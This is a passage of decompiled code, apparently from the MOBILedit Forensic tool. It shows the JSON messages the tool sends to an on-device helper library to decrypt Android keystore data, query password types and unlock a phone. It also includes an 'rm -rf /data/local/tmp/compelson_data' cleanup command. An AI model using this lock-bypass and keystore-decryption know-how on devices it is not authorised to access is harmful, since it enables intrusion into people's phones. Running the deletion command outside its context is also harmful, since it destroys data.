  QByteArray local_80 [8];
  QJsonObject local_78 [16];
  QJsonValue local_68 [24];
  QTypedArrayData<> *local_50;
  QJsonObject local_48 [16];
  QJsonArray local_38 [16];
  QString local_28 [16];
  QString local_18 [16];
  
  uVar6 = FUN_1404101f0(param_1,param_9);
  if ((char)uVar6 != '\0') {
    QJsonObject::QJsonObject(local_78);
    QJsonValue::QJsonValue(local_68,"decrypt");
    local_c0 = QString::fromAscii_helper("action",6);
    QJsonObject::insert(local_78,local_90,(QJsonValue *)&local_c0);
    QString::~QString((QString *)&local_c0);
    QJsonValue::~QJsonValue(local_68);
    QJsonValue::QJsonValue(local_68,param_2);
    local_c0 = QString::fromAscii_helper("key_namespace",0xd);
    QJsonObject::insert(local_78,local_90,(QJsonValue *)&local_c0);
    QString::~QString((QString *)&local_c0);
    QJsonValue::~QJsonValue(local_68);
    QJsonValue::QJsonValue(local_68,param_4);
    local_c0 = QString::fromAscii_helper("key_alias",9);
    QJsonObject::insert(local_78,local_90,(QJsonValue *)&local_c0);
    QString::~QString((QString *)&local_c0);
    QJsonValue::~QJsonValue(local_68);
    QJsonArray::QJsonArray(local_38);
    puVar11 = (undefined8 *)*param_6;
    puVar2 = (undefined8 *)*puVar11;
    while (puVar2 != puVar11) {
      QJsonObject::QJsonObject((QJsonObject *)local_90);
      QJsonValue::QJsonValue(local_a8,(ulonglong)*(uint *)(puVar2 + 4));
      local_c0 = QString::fromAscii_helper("tag",3);
      QJsonObject::insert((QJsonObject *)local_90,local_28,(QJsonValue *)&local_c0);
      QString::~QString((QString *)&local_c0);
      QJsonValue::~QJsonValue(local_a8);
      QJsonValue::QJsonValue(local_a8,puVar2[6]);
      local_50 = QString::fromAscii_helper("f",1);
      QJsonObject::insert((QJsonObject *)local_90,local_18,(QJsonValue *)&local_50);
      QString::~QString((QString *)&local_50);
      QJsonValue::~QJsonValue(local_a8);
      pQVar7 = (QByteArray *)QByteArray::fromStdString(local_b8);
      QByteArray::toHex(pQVar7);
      pQVar8 = (QString *)QString::fromLocal8Bit(local_80);
      QJsonValue::QJsonValue(local_a8,pQVar8);
      local_c8 = QString::fromAscii_helper("blob",4);
      QJsonObject::insert((QJsonObject *)local_90,(QString *)local_68,(QJsonValue *)&local_c8);
      QString::~QString((QString *)&local_c8);
      QJsonValue::~QJsonValue(local_a8);
      QString::~QString((QString *)local_80);
      QByteArray::~QByteArray((QByteArray *)&local_b0);
      QByteArray::~QByteArray((QByteArray *)local_b8);
      QJsonValue::QJsonValue(local_a8,(QJsonObject *)local_90);
      QJsonArray::append(local_38,local_a8);
      QJsonValue::~QJsonValue(local_a8);
      QJsonObject::~QJsonObject((QJsonObject *)local_90);
      puVar3 = (undefined8 *)puVar2[2];
      if (*(char *)((longlong)puVar3 + 0x19) == '\0') {
        cVar1 = *(char *)((longlong)*puVar3 + 0x19);
        puVar2 = puVar3;
        puVar3 = (undefined8 *)*puVar3;
        while (cVar1 == '\0') {
          cVar1 = *(char *)((longlong)*puVar3 + 0x19);
          puVar2 = puVar3;
          puVar3 = (undefined8 *)*puVar3;
        }
      }
      else {
        cVar1 = *(char *)((longlong)puVar2[1] + 0x19);
        puVar4 = (undefined8 *)puVar2[1];
        puVar3 = puVar2;
        while ((puVar2 = puVar4, cVar1 == '\0' && (puVar3 == (undefined8 *)puVar2[2]))) {
          cVar1 = *(char *)((longlong)puVar2[1] + 0x19);
          puVar4 = (undefined8 *)puVar2[1];
          puVar3 = puVar2;
        }
      }
    }
    QJsonValue::QJsonValue(local_a8,local_38);
    local_c8 = QString::fromAscii_helper("in_params",9);
    QJsonObject::insert(local_78,(QString *)local_68,(QJsonValue *)&local_c8);
    QString::~QString((QString *)&local_c8);
    QJsonValue::~QJsonValue(local_a8);
    QByteArray::toHex(param_7);
    pQVar8 = (QString *)QString::fromUtf8((QByteArray *)local_b8);
    QJsonValue::QJsonValue(local_a8,pQVar8);
    local_c8 = QString::fromAscii_helper("encrypted_data",0xe);
    QJsonObject::insert(local_78,(QString *)local_68,(QJsonValue *)&local_c8);
    QString::~QString((QString *)&local_c8);
    QJsonValue::~QJsonValue(local_a8);
    QString::~QString((QString *)local_b8);
    QByteArray::~QByteArray((QByteArray *)&local_b0);
    FUN_1404116c0(param_1,local_78);
    FUN_14040ff30(param_1,local_48,param_9,10000);
    local_c8 = QString::fromAscii_helper("status",6);
    pQVar9 = (QJsonValue *)QJsonObject::value(local_48,(QString *)local_a8);
    pQVar8 = (QString *)QJsonValue::toString(pQVar9);
    bVar5 = QString::operator==(pQVar8,"success");
    QString::~QString((QString *)local_b8);
    QJsonValue::~QJsonValue(local_a8);
    QString::~QString((QString *)&local_c8);
    if (bVar5) {
      local_c8 = QString::fromAscii_helper("decrypted_data",0xe);
      pQVar9 = (QJsonValue *)QJsonObject::value(local_48,(QString *)local_a8);
      pQVar8 = (QString *)QJsonValue::toString(pQVar9);
      QString::toLocal8Bit(pQVar8);
      pQVar7 = (QByteArray *)QByteArray::fromHex((QByteArray *)local_b8);
      QByteArray::operator=(param_8,pQVar7);
      QByteArray::~QByteArray((QByteArray *)local_b8);
      QByteArray::~QByteArray((QByteArray *)&local_b0);
      QString::~QString((QString *)local_80);
      QJsonValue::~QJsonValue(local_a8);
      QString::~QString((QString *)&local_c8);
      uVar6 = 1;
    }
    else {
      lVar10 = FUN_1400e1f80();
      puVar11 = FUN_140565240(lVar10,&local_b0,2,
                              "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AndroidDeviceBinaryCommunication.cpp"
                              ,0xb4);
      this = QTextStream::operator<<((QTextStream *)*puVar11,"Keystore decrypt failed: ");
      local_c8 = QString::fromAscii_helper("reason",6);
      pQVar9 = (QJsonValue *)QJsonObject::value(local_48,(QString *)local_a8);
      pQVar8 = (QString *)QJsonValue::toString(pQVar9);
      QTextStream::operator<<(this,pQVar8);
      QString::~QString((QString *)local_b8);
      QJsonValue::~QJsonValue(local_a8);
      QString::~QString((QString *)&local_c8);
      if (local_b0 != (undefined8 *)0x0) {
        (**(code **)*local_b0)(local_b0,1);
      }
      uVar6 = 0;
    }
    QJsonObject::~QJsonObject(local_48);
    QJsonArray::~QJsonArray(local_38);
    QJsonObject::~QJsonObject(local_78);
  }
  return uVar6;
}


/* [VA: 0x14040fa50 | MOBILeditForensic.exe.c:665217] */
void FUN_14040fa50(QListData *param_1,int param_2)

{
  int iVar1;
  void **ppvVar2;
  Data *pDVar3;
  void **ppvVar4;
  void **ppvVar5;
  
  ppvVar2 = QListData::begin(param_1);
  pDVar3 = QListData::detach(param_1,param_2);
  ppvVar4 = QListData::end(param_1);
  ppvVar5 = QListData::begin(param_1);
  FUN_1403af240(param_1,ppvVar5,ppvVar4,(longlong *)ppvVar2);
  if (*(int *)pDVar3 != 0) {
    if (*(int *)pDVar3 == -1) {
      return;
    }
    LOCK();
    iVar1 = *(int *)pDVar3;
    *(int *)pDVar3 = *(int *)pDVar3 + -1;
    UNLOCK();
    if (iVar1 != 1) {
      return;
    }
  }
  FUN_14040f310(param_1,pDVar3);
  return;
}


/* [VA: 0x14040fae0 | MOBILeditForensic.exe.c:665249] */
int * FUN_14040fae0(longlong param_1,int *param_2,int *param_3,longlong param_4)

{
  bool bVar1;
  undefined8 uVar2;
  QJsonValue *pQVar3;
  QString *pQVar4;
  longlong lVar5;
  undefined8 *puVar6;
  QTextStream *this;
  QTypedArrayData<> *local_b8;
  int local_b0;
  undefined4 uStack_ac;
  code *local_a8;
  QString local_a0 [8];
  QJsonObject local_98 [16];
  QJsonObject local_88 [16];
  QString local_78 [8];
  int local_70;
  undefined8 local_60;
  int local_58;
  QJsonArray local_48 [16];
  undefined8 local_38;
  int local_30;
  QString local_20 [24];
  
  uVar2 = FUN_1404101f0(param_1,param_4);
  if ((char)uVar2 == '\0') {
    *param_2 = 1;
    *(undefined1 *)(param_2 + 1) = 1;
    *(code **)(param_2 + 2) = shared_null_exref;
  }
  else {
    QJsonObject::QJsonObject(local_88);
    QJsonValue::QJsonValue((QJsonValue *)&local_38,"info");
    local_b8 = QString::fromAscii_helper("action",6);
    QJsonObject::insert(local_88,local_78,(QJsonValue *)&local_b8);
    QString::~QString((QString *)&local_b8);
    QJsonValue::~QJsonValue((QJsonValue *)&local_38);
    FUN_14040e830(param_1,local_88,param_3);
    FUN_1404116c0(param_1,local_88);
    FUN_14040ff30(param_1,local_98,param_4,5000);
    local_b8 = QString::fromAscii_helper("status",6);
    pQVar3 = (QJsonValue *)QJsonObject::value(local_98,local_78);
    pQVar4 = (QString *)QJsonValue::toString(pQVar3);
    bVar1 = QString::operator==(pQVar4,"success");
    QString::~QString(local_a0);
    QJsonValue::~QJsonValue((QJsonValue *)local_78);
    QString::~QString((QString *)&local_b8);
    if (bVar1) {
      local_b0 = 1;
      uStack_ac._0_1_ = 1;
      local_a8 = shared_null_exref;
      local_b8 = QString::fromAscii_helper("batch_size",10);
      pQVar3 = (QJsonValue *)QJsonObject::value(local_98,local_78);
      local_b0 = QJsonValue::toInt(pQVar3,1);
      QJsonValue::~QJsonValue((QJsonValue *)local_78);
      QString::~QString((QString *)&local_b8);
      local_b8 = QString::fromAscii_helper("batch_size",10);
      bVar1 = QJsonObject::contains(local_98,(QString *)&local_b8);
      uStack_ac = CONCAT31(uStack_ac._1_3_,bVar1);
      QString::~QString((QString *)&local_b8);
      local_b8 = QString::fromAscii_helper("password_type",0xd);
      pQVar3 = (QJsonValue *)QJsonObject::value(local_98,local_20);
      QJsonValue::toArray(pQVar3);
      QJsonValue::~QJsonValue((QJsonValue *)local_20);
      QString::~QString((QString *)&local_b8);
      QJsonArray::begin(local_48);
      QJsonArray::end(local_48);
      if (local_58 != local_70) {
        do {
          local_38 = local_60;
          local_30 = local_58 * 2;
          pQVar4 = (QString *)QJsonValueRef::toString((QJsonValueRef *)&local_38);
          FUN_14010cec0((QListData *)&local_a8,pQVar4);
          QString::~QString(local_a0);
          local_58 = local_58 + 1;
        } while (local_58 != local_70);
      }
      QJsonArray::~QJsonArray(local_48);
      *param_2 = local_b0;
      *(undefined1 *)(param_2 + 1) = (undefined1)uStack_ac;
      *(code **)(param_2 + 2) = local_a8;
      local_a8 = shared_null_exref;
      FUN_14010aaa0(&local_a8);
    }
    else {
      lVar5 = FUN_1400e1f80();
      puVar6 = FUN_140565240(lVar5,(undefined8 *)&local_b0,2,
                             "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AndroidDeviceBinaryCommunication.cpp"
                             ,0x6e);
      this = QTextStream::operator<<((QTextStream *)*puVar6,"Password info failed: ");
      local_b8 = QString::fromAscii_helper("reason",6);
      pQVar3 = (QJsonValue *)QJsonObject::value(local_98,local_20);
      pQVar4 = (QString *)QJsonValue::toString(pQVar3);
      QTextStream::operator<<(this,pQVar4);
      QString::~QString(local_a0);
      QJsonValue::~QJsonValue((QJsonValue *)local_20);
      QString::~QString((QString *)&local_b8);
      puVar6 = (undefined8 *)CONCAT44(uStack_ac,local_b0);
      if (puVar6 != (undefined8 *)0x0) {
        (**(code **)*puVar6)(puVar6,1);
      }
      *param_2 = 1;
      *(undefined1 *)(param_2 + 1) = 1;
      *(code **)(param_2 + 2) = shared_null_exref;
    }
    QJsonObject::~QJsonObject(local_98);
    QJsonObject::~QJsonObject(local_88);
  }
  return param_2;
}


/* [VA: 0x14040fec0 | MOBILeditForensic.exe.c:665364] */
void FUN_14040fec0(int param_1,void *param_2)

{
  QMutex *local_18 [2];
  
  if (param_1 == 0) {
    if (param_2 != (void *)0x0) {
      thunk_FUN_140e3676c(param_2);
      return;
    }
  }
  else if (param_1 == 1) {
    local_18[0] = *(QMutex **)((longlong)param_2 + 0x10);
    if (local_18[0] != (QMutex *)0x0) {
      QMutex::lock(local_18[0]);
      local_18[0] = (QMutex *)((ulonglong)local_18[0] | 1);
    }
    QWaitCondition::wakeOne(*(QWaitCondition **)((longlong)param_2 + 0x18));
    QMutexLocker::~QMutexLocker((QMutexLocker *)local_18);
    return;
  }
  return;
}


/* [VA: 0x14040ff30 | MOBILeditForensic.exe.c:665390] */
QJsonObject * FUN_14040ff30(longlong param_1,QJsonObject *param_2,longlong param_3,uint param_4)

{
  longlong *plVar1;
  ushort uVar2;
  longlong *plVar3;
  bool bVar4;
  longlong lVar5;
  QByteArray *pQVar6;
  QJsonDocument *this;
  __int64 _Var7;
  longlong *plVar8;
  QByteArray local_98 [8];
  longlong *local_90;
  longlong *local_88;
  QJsonObject local_80 [24];
  undefined8 local_68;
  longlong *plStack_60;
  undefined8 local_58;
  longlong *plStack_50;
  undefined8 local_40;
  undefined8 uStack_38;
  
  lVar5 = FUN_140399190((longlong *)(param_1 + 8));
  plVar3 = *(longlong **)(lVar5 + 0x48);
  local_88 = plVar3;
  if (plVar3 == (longlong *)0x0) {
    plVar8 = FUN_140344f90(&local_90);
    plVar8 = (longlong *)FUN_140111c70(plVar8);
    if (local_90 != (longlong *)0x0) {
      LOCK();
      plVar1 = local_90 + 2;
      lVar5 = *plVar1;
      *(int *)plVar1 = (int)*plVar1 + -1;
      UNLOCK();
      if (((int)lVar5 == 1) && (local_90 != (longlong *)0x0)) {
        (**(code **)(*local_90 + 0x18))(local_90,1);
      }
    }
  }
  else {
    LOCK();
    *(int *)(plVar3 + 2) = (int)plVar3[2] + 1;
    UNLOCK();
    plVar8 = plVar3;
  }
  FUN_140344b60(plVar8,&local_68);
  if (plVar3 != (longlong *)0x0) {
    LOCK();
    plVar8 = plVar3 + 2;
    lVar5 = *plVar8;
    *(int *)plVar8 = (int)*plVar8 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)(*plVar3 + 0x18))(plVar3,1);
    }
  }
  local_40 = 0x8000000000000000;
  uStack_38 = 0x8000000000000000;
  QElapsedTimer::start((QElapsedTimer *)&local_40);
  QByteArray::QByteArray(local_98);
  while( true ) {
    uVar2 = *(ushort *)(param_1 + 0x1e);
    if (plStack_60 != (longlong *)0x0) {
      LOCK();
      *(int *)(plStack_60 + 1) = (int)plStack_60[1] + 1;
      UNLOCK();
    }
    local_58 = local_68;
    plStack_50 = plStack_60;
    pQVar6 = FUN_1403458e0((QByteArray *)&local_90,&local_58,0xa00000b,(uint)uVar2);
    QByteArray::append(local_98,pQVar6);
    QByteArray::~QByteArray((QByteArray *)&local_90);
    if (*(char *)(param_3 + 0x10) != '\0') {
      *(undefined1 *)(param_1 + 0x1c) = 0;
      QJsonObject::QJsonObject(param_2);
      QByteArray::~QByteArray(local_98);
      if (plStack_60 == (longlong *)0x0) {
        return param_2;
      }
      FUN_1400ec010(plStack_60);
      return param_2;
    }
    this = (QJsonDocument *)
           QJsonDocument::fromJson((QByteArray *)&local_88,(QJsonParseError *)local_98);
    QJsonDocument::object(this);
    QJsonDocument::~QJsonDocument((QJsonDocument *)&local_88);
    bVar4 = QJsonObject::isEmpty(local_80);
    if (!bVar4) {
      QJsonObject::QJsonObject(param_2,local_80);
      QJsonObject::~QJsonObject(local_80);
      QByteArray::~QByteArray(local_98);
      if (plStack_60 == (longlong *)0x0) {
        return param_2;
      }
      FUN_1400ec010(plStack_60);
      return param_2;
    }
    if ((param_4 != 0) &&
       (_Var7 = QElapsedTimer::elapsed((QElapsedTimer *)&local_40),
       (longlong)(ulonglong)param_4 < _Var7)) break;
    Sleep(100);
    QJsonObject::~QJsonObject(local_80);
  }
  *(undefined1 *)(param_1 + 0x1c) = 0;
  QJsonObject::QJsonObject(param_2);
  QJsonObject::~QJsonObject(local_80);
  QByteArray::~QByteArray(local_98);
  if (plStack_60 != (longlong *)0x0) {
    FUN_1400ec010(plStack_60);
  }
  return param_2;
}


/* [VA: 0x1404101f0 | MOBILeditForensic.exe.c:665506] */
ulonglong FUN_1404101f0(longlong param_1,longlong param_2)

{
  longlong *plVar1;
  int *piVar2;
  bool bVar3;
  int iVar4;
  undefined8 in_RAX;
  undefined8 uVar5;
  QJsonValue *pQVar6;
  longlong lVar7;
  undefined8 *puVar8;
  QTextStream *pQVar9;
  ulonglong extraout_RAX;
  undefined8 extraout_RAX_00;
  QTypedArrayData<> *local_res8;
  undefined8 *local_res18 [2];
  QJsonObject local_48 [16];
  QString local_38 [8];
  longlong *local_30;
  
  if (*(char *)(param_1 + 0x1c) != '\0') {
LAB_140410416:
    return CONCAT71((int7)((ulonglong)in_RAX >> 8),1);
  }
  uVar5 = FUN_140410c80(param_1);
  if ((char)uVar5 != '\0') {
    bVar3 = FUN_140410490(param_1);
    if (bVar3) {
      FUN_14040ff30(param_1,local_48,param_2,120000);
      local_res8 = QString::fromAscii_helper("protocol_version",0x10);
      pQVar6 = (QJsonValue *)QJsonObject::value(local_48,local_38);
      iVar4 = QJsonValue::toInt(pQVar6,0);
      QJsonValue::~QJsonValue((QJsonValue *)local_38);
      QString::~QString((QString *)&local_res8);
      if (iVar4 != 4) {
        lVar7 = FUN_1400e1f80();
        puVar8 = FUN_140565240(lVar7,local_res18,2,
                               "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AndroidDeviceBinaryCommunication.cpp"
                               ,0x4e);
        pQVar9 = QTextStream::operator<<((QTextStream *)*puVar8,"Invalid protocol version: ");
        local_res8 = QString::fromAscii_helper("protocol_version",0x10);
        pQVar6 = (QJsonValue *)QJsonObject::value(local_48,local_38);
        iVar4 = QJsonValue::toInt(pQVar6,0);
        QTextStream::operator<<(pQVar9,iVar4);
        QJsonValue::~QJsonValue((QJsonValue *)local_38);
        QString::~QString((QString *)&local_res8);
        if (local_res18[0] != (undefined8 *)0x0) {
          (**(code **)*local_res18[0])(local_res18[0],1);
        }
        QJsonObject::~QJsonObject(local_48);
        return extraout_RAX & 0xffffffffffffff00;
      }
      local_res8 = QString::fromAscii_helper("compelson_data",0xe);
      bVar3 = QString::endsWith((QString *)(param_1 + 0x20),(QString *)&local_res8,1);
      QString::~QString((QString *)&local_res8);
      if (bVar3) {
        lVar7 = FUN_140399190((longlong *)(param_1 + 8));
        local_res8 = QString::fromAscii_helper("rm -rf /data/local/tmp/compelson_data",0x25);
        puVar8 = FUN_140bba4b0(lVar7,(undefined8 *)local_38,0x22,(QString *)&local_res8);
        FUN_1401191c0((longlong *)*puVar8);
        if (local_30 != (longlong *)0x0) {
          LOCK();
          plVar1 = local_30 + 1;
          lVar7 = *plVar1;
          *(int *)plVar1 = (int)*plVar1 + -1;
          UNLOCK();
          if ((int)lVar7 == 1) {
            (**(code **)*local_30)(local_30);
            LOCK();
            piVar2 = (int *)((longlong)local_30 + 0xc);
            iVar4 = *piVar2;
            *piVar2 = *piVar2 + -1;
            UNLOCK();
            if (iVar4 == 1) {
              (**(code **)(*local_30 + 8))(local_30);
            }
          }
        }
      }
      *(undefined1 *)(param_1 + 0x1c) = 1;
      QJsonObject::~QJsonObject(local_48);
      in_RAX = extraout_RAX_00;
      goto LAB_140410416;
    }
  }
  lVar7 = FUN_1400e1f80();
  puVar8 = FUN_140565240(lVar7,&local_res8,2,
                         "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AndroidDeviceBinaryCommunication.cpp"
                         ,0x49);
  pQVar9 = QTextStream::operator<<((QTextStream *)*puVar8,"Cannot start binary");
  if (local_res8 != (QTypedArrayData<> *)0x0) {
    pQVar9 = (QTextStream *)(*(code *)**(undefined8 **)local_res8)(local_res8,1);
  }
  return (ulonglong)pQVar9 & 0xffffffffffffff00;
}


/* [VA: 0x140410490 | MOBILeditForensic.exe.c:665605] */
bool FUN_140410490(longlong param_1)

{
  QChar *pQVar1;
  QTypedArrayData<> *pQVar2;
  int iVar3;
  longlong *plVar4;
  QChar *pQVar5;
  bool bVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  longlong lVar10;
  QString *pQVar11;
  undefined8 *puVar12;
  longlong *plVar13;
  QByteArray *pQVar14;
  QJsonDocument *this;
  QJsonValue *pQVar15;
  uint uVar16;
  uint uVar17;
  short sVar18;
  undefined8 local_res10;
  QTypedArrayData<> *local_res18;
  QString local_res20 [8];
  longlong local_108;
  QChar *pQStack_100;
  QTypedArrayData<> *local_f8;
  longlong *local_f0;
  longlong local_e8;
  QChar *pQStack_e0;
  QTypedArrayData<> *local_d8;
  QTypedArrayData<> *local_d0;
  QTypedArrayData<> *local_c8;
  QJsonObject local_c0 [8];
  longlong local_b8;
  QChar *pQStack_b0;
  QJsonArray local_a8 [16];
  QByteArray local_98 [8];
  QByteArray local_90 [8];
  undefined8 *local_88;
  QJsonObject *local_80;
  undefined8 local_78;
  QString local_70 [24];
  undefined1 local_58 [8];
  longlong local_50;
  QChar *pQStack_48;
  QString local_40 [24];
  
  uVar8 = 0;
  local_res10 = (QTypedArrayData<> *)((ulonglong)local_res10 & 0xffffffff00000000);
  local_res18 = QString::fromAscii_helper("android_decrypt_main.so",0x17);
  if (*(int *)(param_1 + 0x18) == 1) {
    QString::operator=((QString *)&local_res18,"android_decrypt_mainKeystore.so");
  }
  local_res10 = QString::fromAscii_helper("%1/%2",5);
  iVar7 = *(int *)(local_res10 + 4);
  pQStack_e0 = QString::data((QString *)&local_res10);
  iVar3 = *(int *)(local_res18 + 4);
  local_e8 = (longlong)iVar7;
  pQStack_100 = QString::data((QString *)&local_res18);
  local_c0[0] = (QJsonObject)0x2;
  iVar7 = *(int *)(*(longlong *)(param_1 + 0x20) + 4);
  local_108 = (longlong)iVar3;
  local_b8 = (longlong)iVar3;
  pQStack_b0 = pQStack_100;
  pQStack_48 = QString::data((QString *)(param_1 + 0x20));
  local_58[0] = 2;
  local_88 = (undefined8 *)local_58;
  local_80 = local_c0;
  local_78 = 0;
  local_108 = local_e8;
  pQStack_100 = pQStack_e0;
  local_50 = (longlong)iVar7;
  QtPrivate::argToQString(local_res20,&local_108,2,&local_88);
  uVar17 = 0xe0;
  QString::~QString((QString *)&local_res10);
  lVar10 = FUN_140399190((longlong *)(param_1 + 8));
  pQVar11 = (QString *)QString::QString((QString *)&local_f8,local_res20);
  puVar12 = FUN_140bba4b0(lVar10,&local_108,0x23,pQVar11);
  (**(code **)(*(longlong *)*puVar12 + 0xa8))();
  pQVar5 = pQStack_100;
  if (pQStack_100 != (QChar *)0x0) {
    LOCK();
    pQVar1 = pQStack_100 + 8;
    iVar7 = *(int *)pQVar1;
    *(int *)pQVar1 = *(int *)pQVar1 + -1;
    UNLOCK();
    if (iVar7 == 1) {
      (*(code *)**(undefined8 **)pQStack_100)(pQStack_100);
      LOCK();
      pQVar1 = pQVar5 + 0xc;
      iVar7 = *(int *)pQVar1;
      *(int *)pQVar1 = *(int *)pQVar1 + -1;
      UNLOCK();
      if (iVar7 == 1) {
        (**(code **)(*(longlong *)pQVar5 + 8))(pQVar5);
      }
    }
  }
  lVar10 = FUN_140399190((longlong *)(param_1 + 8));
  plVar4 = *(longlong **)(lVar10 + 0x48);
  local_f0 = plVar4;
  if (plVar4 == (longlong *)0x0) {
    plVar13 = FUN_140344f90(&local_res10);
    plVar13 = (longlong *)FUN_140111c70(plVar13);
    if (local_res10 != (QTypedArrayData<> *)0x0) {
      LOCK();
      pQVar2 = local_res10 + 0x10;
      iVar7 = *(int *)pQVar2;
      *(int *)pQVar2 = *(int *)pQVar2 + -1;
      UNLOCK();
      if ((iVar7 == 1) && (local_res10 != (QTypedArrayData<> *)0x0)) {
        (**(code **)(*(longlong *)local_res10 + 0x18))(local_res10,1);
      }
    }
  }
  else {
    LOCK();
    *(int *)(plVar4 + 2) = (int)plVar4[2] + 1;
    UNLOCK();
    plVar13 = plVar4;
  }
  puVar12 = FUN_140344b60(plVar13,(undefined8 *)local_58);
  pQVar14 = FUN_1403458e0(local_90,puVar12,0xa00000b,0);
  this = (QJsonDocument *)QJsonDocument::fromJson(local_98,(QJsonParseError *)pQVar14);
  QJsonDocument::array(this);
  QJsonDocument::~QJsonDocument((QJsonDocument *)local_98);
  QByteArray::~QByteArray(local_90);
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar13 = plVar4 + 2;
    lVar10 = *plVar13;
    *(int *)plVar13 = (int)*plVar13 + -1;
    UNLOCK();
    if ((int)lVar10 == 1) {
      (**(code **)(*plVar4 + 0x18))(plVar4,1);
    }
  }
  QJsonArray::begin(local_a8);
  QJsonArray::end(local_a8);
  iVar7 = (int)pQStack_e0;
  uVar9 = uVar8;
  do {
    if (iVar7 == (int)local_80) {
      sVar18 = (short)uVar9;
      if (sVar18 == 0) {
        QJsonArray::~QJsonArray(local_a8);
        QString::~QString(local_res20);
        QString::~QString((QString *)&local_res18);
      }
      else {
        *(short *)(param_1 + 0x1e) = sVar18;
        QJsonArray::~QJsonArray(local_a8);
        QString::~QString(local_res20);
        QString::~QString((QString *)&local_res18);
      }
      return sVar18 != 0;
    }
    local_108 = local_e8;
    pQStack_100 = (QChar *)CONCAT44(pQStack_100._4_4_,iVar7 * 2);
    bVar6 = QJsonValueRef::isObject((QJsonValueRef *)&local_108);
    if (bVar6) {
      QJsonValueRef::toObject((QJsonValueRef *)&local_108);
      local_d0 = QString::fromAscii_helper("command",7);
      local_res10 = (QTypedArrayData<> *)(CONCAT44(local_res10._4_4_,uVar17) | 1);
      pQVar15 = (QJsonValue *)QJsonObject::value(local_c0,local_70);
      local_res10 = (QTypedArrayData<> *)(CONCAT44(local_res10._4_4_,uVar17) | 3);
      pQVar11 = (QString *)QJsonValue::toString(pQVar15);
      uVar16 = uVar17 | 7;
      local_res10 = (QTypedArrayData<> *)(CONCAT44(local_res10._4_4_,uVar17) | 7);
      bVar6 = operator==(pQVar11,local_res20);
      if (bVar6) {
        local_d8 = QString::fromAscii_helper("pid",3);
        local_res10 = (QTypedArrayData<> *)(CONCAT44(local_res10._4_4_,uVar17) | 0xf);
        pQVar15 = (QJsonValue *)QJsonObject::value(local_c0,local_40);
        uVar16 = uVar17 | 0x1f;
        local_res10 = (QTypedArrayData<> *)(CONCAT44(local_res10._4_4_,uVar17) | 0x1f);
        iVar7 = QJsonValue::toInt(pQVar15,0);
        if (iVar7 <= (int)uVar8) goto LAB_14041088d;
        bVar6 = true;
      }
      else {
LAB_14041088d:
        bVar6 = false;
      }
      if ((uVar16 & 0x10) != 0) {
        uVar16 = uVar16 & 0xffffffef;
        QJsonValue::~QJsonValue((QJsonValue *)local_40);
      }
      if ((uVar16 & 8) != 0) {
        uVar16 = uVar16 & 0xfffffff7;
        QString::~QString((QString *)&local_d8);
      }
      if ((uVar16 & 4) != 0) {
        uVar16 = uVar16 & 0xfffffffb;
        QString::~QString((QString *)&local_f0);
      }
      if ((uVar16 & 2) != 0) {
        uVar16 = uVar16 & 0xfffffffd;
        QJsonValue::~QJsonValue((QJsonValue *)local_70);
      }
      uVar17 = uVar16 & 0xfffffffe;
      QString::~QString((QString *)&local_d0);
      if (bVar6) {
        local_c8 = QString::fromAscii_helper("pid",3);
        pQVar15 = (QJsonValue *)QJsonObject::value(local_c0,local_70);
        uVar8 = QJsonValue::toInt(pQVar15,0);
        QJsonValue::~QJsonValue((QJsonValue *)local_70);
        QString::~QString((QString *)&local_c8);
        local_f8 = QString::fromAscii_helper("port",4);
        pQVar15 = (QJsonValue *)QJsonObject::value(local_c0,local_70);
        uVar9 = QJsonValue::toInt(pQVar15,0);
        uVar9 = uVar9 & 0xffff;
        QJsonValue::~QJsonValue((QJsonValue *)local_70);
        QString::~QString((QString *)&local_f8);
      }
      QJsonObject::~QJsonObject(local_c0);
    }
    iVar7 = (int)pQStack_e0 + 1;
    pQStack_e0 = (QChar *)CONCAT44(pQStack_e0._4_4_,iVar7);
  } while( true );
}


/* [VA: 0x140410a60 | MOBILeditForensic.exe.c:665831] */
undefined8 FUN_140410a60(longlong param_1,int *param_2,longlong param_3)

{
  bool bVar1;
  undefined8 uVar2;
  QJsonValue *pQVar3;
  QString *pQVar4;
  longlong lVar5;
  undefined8 *puVar6;
  QTextStream *this;
  QTypedArrayData<> *local_res20;
  QString local_58 [8];
  undefined8 *local_50 [2];
  QJsonObject local_40 [16];
  QJsonObject local_30 [16];
  QJsonValue local_20 [24];
  
  uVar2 = FUN_1404101f0(param_1,param_3);
  if ((char)uVar2 != '\0') {
    QJsonObject::QJsonObject(local_40);
    QJsonValue::QJsonValue(local_20,"unlock");
    local_res20 = QString::fromAscii_helper("action",6);
    QJsonObject::insert(local_40,(QString *)local_50,(QJsonValue *)&local_res20);
    QString::~QString((QString *)&local_res20);
    QJsonValue::~QJsonValue(local_20);
    FUN_14040e830(param_1,local_40,param_2);
    FUN_1404116c0(param_1,local_40);
    FUN_14040ff30(param_1,local_30,param_3,40000);
    local_res20 = QString::fromAscii_helper("status",6);
    pQVar3 = (QJsonValue *)QJsonObject::value(local_30,(QString *)local_20);
    pQVar4 = (QString *)QJsonValue::toString(pQVar3);
    bVar1 = QString::operator==(pQVar4,"success");
    QString::~QString(local_58);
    QJsonValue::~QJsonValue(local_20);
    QString::~QString((QString *)&local_res20);
    if (bVar1) {
      uVar2 = 1;
    }
    else {
      lVar5 = FUN_1400e1f80();
      puVar6 = FUN_140565240(lVar5,local_50,2,
                             "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AndroidDeviceBinaryCommunication.cpp"
                             ,0x91);
      this = QTextStream::operator<<((QTextStream *)*puVar6,"Unlock failed: ");
      local_res20 = QString::fromAscii_helper("reason",6);
      pQVar3 = (QJsonValue *)QJsonObject::value(local_30,(QString *)local_20);
      pQVar4 = (QString *)QJsonValue::toString(pQVar3);
      QTextStream::operator<<(this,pQVar4);
      QString::~QString(local_58);
      QJsonValue::~QJsonValue(local_20);
      QString::~QString((QString *)&local_res20);
      if (local_50[0] != (undefined8 *)0x0) {
        (**(code **)*local_50[0])(local_50[0],1);
      }
      uVar2 = 0;
    }
    QJsonObject::~QJsonObject(local_30);
